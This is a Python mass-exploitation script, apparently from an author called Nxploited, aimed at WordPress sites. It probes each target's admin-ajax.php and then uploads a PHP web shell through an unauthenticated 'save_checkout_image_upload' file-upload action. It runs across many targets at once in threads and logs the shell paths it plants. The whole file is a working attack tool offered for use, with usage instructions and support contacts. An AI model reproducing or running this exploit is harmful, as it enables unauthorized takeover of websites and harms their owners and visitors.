import threading
import requests
import time
import os
import sys
import urllib3
from rich.console import Console
from rich.text import Text
from rich.panel import Panel
from rich.progress import Progress, SpinnerColumn, BarColumn, TextColumn, TimeElapsedColumn
from rich.theme import Theme
from rich import box
from datetime import datetime
import re
from random import randint

init_theme = Theme({
    "banner": "bold cyan",
    "author": "bold yellow",
    "usage": "bold green",
    "info": "bold magenta",
    "success": "bold white on green",
    "error": "bright_black",
    "vuln": "bold yellow",
    "result": "bold white on green",
    "fail": "white on bright_black",
    "highlight": "bold blue",
    "progress": "bold magenta"
})
console = Console(theme=init_theme)
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
os.environ['NO_PROXY'] = '*'

Nxploited_user_agent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
Nxploited_success_file = "success_results.txt"
Nxploited_uploaded_shells_file = "uploaded_shells.txt"
Nxploited_shell_local_file = "shell.php"  # The local shell file to upload

def animated_banner():
    banner = """    
    @@@@@@@  @@@  @@@  @@@@@@@@              @@@@@@    @@@@@@@@    @@@@@@   @@@@@@@
    ... Nxploited Banner ...
    """
    info = "\n[highlight]Mass Exploits | Nxploited ( Khaled Alenazi )[/highlight]\n"
    for i, line in enumerate(banner.splitlines()):
        color = f"rgb({randint(90,255)},{randint(175,255)},{randint(175,255)})"
        console.print(Text(line, style=color))
        time.sleep(0.01)
    console.print(info)
    time.sleep(0.18)

def show_info_box():
    info_text = (
        "[author]Author:[/] Nxploited (Khaled Alenazi)\n"
        "[author]GitHub:[/] https://github.com/Nxploited\n"
        "[author]Telegram Channel:[/] @KNxploited\n"
        "[author]Telegram:[/] https://t.me/KNxploited"
    )
    console.print(Panel(info_text, box=box.ROUNDED, style="info", border_style="magenta"))

def show_usage_box():
    usage = (
        "[usage]Usage:[/]\n"
        "1. Place target URLs in [bold]list.txt[/], one per line.\n"
        "2. Place your shell file named [bold]shell.php[/] in the same folder.\n"
        "3. Run: [bold cyan]python Nxploited.py[/]\n"
        "4. Results will be saved in [bold]success_results.txt[/].\n"
        "5. For support, contact [bold magenta]@KNxploited[/] on Telegram."
    )
    console.print(Panel(usage, box=box.ROUNDED, style="usage", border_style="green"))

def wait_enter():
    console.print(Panel("[bold magenta]Press ENTER to start exploitation...[/bold magenta]", box=box.SQUARE, style="info"))
    input()

def Nxploited_internet_check():
    while True:
        try:
            requests.head("https://www.google.com", timeout=4)
            return True
        except Exception:
            console.print("[error]Internet disconnected. Waiting to resume...[/error]")
            time.sleep(5)

def Nxploited_parse_args():
    list_file = console.input("[bold yellow]Enter targets file name (e.g., list.txt):[/] ").strip()
    threads = console.input("[bold yellow]Enter number of threads (default 10):[/] ").strip()
    if not threads.isdigit() or int(threads) < 1:
        threads = 10
    else:
        threads = int(threads)
    return list_file, threads

def Nxploited_read_targets(filename):
    targets = []
    with open(filename, "r") as f:
        with Progress(
            SpinnerColumn(),
            TextColumn("[progress.description]{task.description}"),
            BarColumn(),
            TextColumn("{task.completed}/{task.total}"),
            TimeElapsedColumn(),
            transient=True,
            console=console
        ) as progress:
            task = progress.add_task("Loading targets...", total=sum(1 for _ in open(filename)))
            f.seek(0)
            for line in f:
                url = line.strip()
                if url:
                    if not url.lower().startswith(('http://', 'https://')):
                        url = 'http://' + url
                    targets.append(url)
                progress.update(task, advance=1)
    return targets

def Nxploited_write_result(filename, target):
    with open(filename, "a") as f:
        f.write(f"{target}\n")

def Nxploited_error_short(msg):
    msg = str(msg)
    if "Failed to resolve" in msg or "getaddrinfo failed" in msg:
        return "NETWORK ERROR"
    if "SSLError" in msg or "SSLV3_ALERT_HANDSHAKE_FAILURE" in msg or "TLSV1_ALERT_INTERNAL_ERROR" in msg:
        return "SSL ERROR"
    if "Max retries exceeded" in msg or "Connection aborted" in msg or "RemoteDisconnected" in msg:
        return "CONNECTION ERROR"
    if "404" in msg:
        return "NOT FOUND"
    if "403" in msg:
        return "FORBIDDEN"
    if "415" in msg:
        return "UNSUPPORTED MEDIA"
    if "301" in msg:
        return "REDIRECT"
    if "200" in msg:
        return "NOT VULNERABLE"
    if "<html" in msg or "<!DOCTYPE html" in msg:
        return "UNEXPECTED HTML RESPONSE"
    return "NOT VULNERABLE"

def check_cond_last_char_zero(target_url):
    """First condition: response last char of does_not_exist ajax must be 0"""
    try:
        resp = requests.get(
            f"{target_url.rstrip('/')}/wp-admin/admin-ajax.php?action=does_not_exist",
            headers={"User-Agent": Nxploited_user_agent}, verify=False, timeout=10
        )
        txt = resp.text.replace("\n", "").replace("\r", "")
        if txt and txt[-1] == '0':
            return True, 'last_char_is_zero'
        return False, txt
    except Exception as e:
        return False, str(e)

def check_cond_nojson_on_upload(target_url):
    """Second condition: upload a text file, response must NOT contain json"""
    try:
        proof_file = "/tmp/nxploited-digi-lottery.txt"
        if not os.path.exists(proof_file):
            with open(proof_file, "w") as f:
                f.write("Nxploited Test")
        with open(proof_file, "rb") as f1:
            resp = requests.post(
                f"{target_url.rstrip('/')}/wp-admin/admin-ajax.php?action=save_checkout_image_upload",
                files={"proof_bank_payment_file": f1},
                headers={"User-Agent": Nxploited_user_agent}, verify=False, timeout=12
            )
        text = resp.text
        if not re.search(r'(\{["\']?(success|data|error)["\']?:|\<html|\<body)', text):
            return True, 'no-json'
        return False, text[:120]
    except Exception as e:
        return False, str(e)

def print_success_box(target_url, shell_path):
    panel_text = (
        f"\n[bold white on green]✔️ SHELL UPLOADED SUCCESSFULLY![/bold white on green]\n\n"
        f"[bold blue]Target:[/] [bold white]{target_url}[/]\n"
        f"[bold blue]Shell Path:[/] [bold white]{shell_path}[/]\n"
    )
    console.print(Panel(panel_text, box=box.DOUBLE, style="success", border_style="bright_green"))

def try_find_shell_url(response_text, target_url):
    # Search for shell path in response
    m = re.search(r'(https?://[^\s<"\'>]+/shell\.php)', response_text)
    if m:
        return m.group(1)
    m = re.search(r'(/wp-content/uploads/[^\s<"\'>]*/shell\.php)', response_text)
    if m:
        prefix = "http://" + target_url.strip().split('/')[2] if target_url.startswith('http') else target_url
        return prefix.rstrip('/') + m.group(1)
    dt = datetime.now()
    shell_expected_path = f"/wp-content/uploads/{dt.year}/{str(dt.month).zfill(2)}/shell.php"
    if shell_expected_path in response_text:
        prefix = "http://" + target_url.strip().split('/')[2] if target_url.startswith('http') else target_url
        return prefix.rstrip('/') + shell_expected_path
    return "[Unable to find shell path]"

def send_exploit(target_url):
    if not os.path.exists(Nxploited_shell_local_file):
        console.print(Panel(f"[error]Shell file '{Nxploited_shell_local_file}' not found![/error]", style="error"))
        return False, f"{Nxploited_shell_local_file} not found"
    with open(Nxploited_shell_local_file, "rb") as f:
        files = {
            "proof_bank_payment_file": f
        }
        try:
            resp = requests.post(
                f"{target_url.rstrip('/')}/wp-admin/admin-ajax.php?action=save_checkout_image_upload",
                files=files,
                headers={"User-Agent": Nxploited_user_agent}, verify=False, timeout=16
            )
            shell_path = try_find_shell_url(resp.text, target_url)
            if "shell.php" in shell_path and "Unable" not in shell_path:
                print_success_box(target_url, shell_path)
                Nxploited_write_result(Nxploited_success_file, f"{target_url} | {shell_path}")
                with open(Nxploited_uploaded_shells_file, "a") as shf:
                    shf.write(f"{shell_path}\n")
                return True, shell_path
            dt = datetime.now()
            shell_path_guess = f"{target_url.rstrip('/')}/wp-content/uploads/{dt.year}/{str(dt.month).zfill(2)}/shell.php"
            try:
                head_req = requests.head(shell_path_guess, headers={"User-Agent": Nxploited_user_agent}, verify=False, timeout=6)
                if head_req.status_code == 200:
                    print_success_box(target_url, shell_path_guess)
                    Nxploited_write_result(Nxploited_success_file, f"{target_url} | {shell_path_guess}")
                    with open(Nxploited_uploaded_shells_file, "a") as shf:
                        shf.write(f"{shell_path_guess}\n")
                    return True, shell_path_guess
            except:
                pass
            return False, resp.text
        except Exception as e:
            return False, str(e)

def Nxploited_worker(thread_id, targets, progress_task=None, progress=None):
    for target in targets:
        Nxploited_internet_check()
        cond_met = False
        reasons = []
        cond1, msg1 = check_cond_last_char_zero(target)
        if cond1:
            cond_met = True
            reasons.append("last_char_zero")
        cond2, msg2 = check_cond_nojson_on_upload(target)
        if cond2:
            cond_met = True
            reasons.append("no-json-upload")
        if not cond_met:
            msg1_short = Nxploited_error_short(msg1)
            msg2_short = Nxploited_error_short(msg2)
            console.print(Panel(
                f"{target}\n[bold yellow]Not vulnerable:[/] [bright_black][{msg1_short}, {msg2_short}][/]",
                box=box.ROUNDED, style="error", border_style="bright_black"
            ))
            if progress and progress_task is not None:
                progress.update(progress_task, advance=1)
            continue
        console.print(Panel(
            f"{target}\n[bold green]Target detected as vulnerable ({', '.join(reasons)})[/] - [yellow]Trying to upload shell...[/]",
            box=box.ROUNDED, style="vuln", border_style="yellow"
        ))
        success, shell_path_or_resp = send_exploit(target)
        if not success:
            fail_msg = Nxploited_error_short(shell_path_or_resp)
            console.print(Panel(
                f"{target}\n[bold red]Exploit failed:[/] [bright_black]{fail_msg}[/]",
                box=box.ROUNDED, style="fail", border_style="bright_black"
            ))
        if progress and progress_task is not None:
            progress.update(progress_task, advance=1)

def Nxploited_chunkify(lst, n):
    return [lst[i::n] for i in range(n)]

def Nxploited():
    animated_banner()
    show_info_box()
    show_usage_box()
    wait_enter()
    list_file, num_threads = Nxploited_parse_args()
    targets = Nxploited_read_targets(list_file)
    console.print(Panel(
        f"Preparing threads...",
        box=box.ROUNDED, style="highlight", border_style="blue"
    ))
    time.sleep(0.5)
    target_chunks = Nxploited_chunkify(targets, num_threads)
    threads = []
    with Progress(
        SpinnerColumn(),
        TextColumn("[progress.description]{task.description}"),
        BarColumn(),
        TextColumn("{task.completed}/{task.total}"),
        TimeElapsedColumn(),
        console=console,
        transient=True
    ) as progress:
        total_targets = len(targets)
        progress_task = progress.add_task("[bold cyan]Exploiting targets...[/]", total=total_targets)
        for i in range(num_threads):
            th = threading.Thread(target=Nxploited_worker, args=(i, target_chunks[i], progress_task, progress))
            th.daemon = True
            th.start()
            threads.append(th)
        for th in threads:
            th.join()
    console.print(Panel(
        f"All targets processed. Check [bold green]success_results.txt[/] for results.\nUploaded shells are saved in [bold green]{Nxploited_uploaded_shells_file}[/]",
        box=box.DOUBLE, style="highlight", border_style="cyan"
    ))

if __name__ == "__main__":
    Nxploited()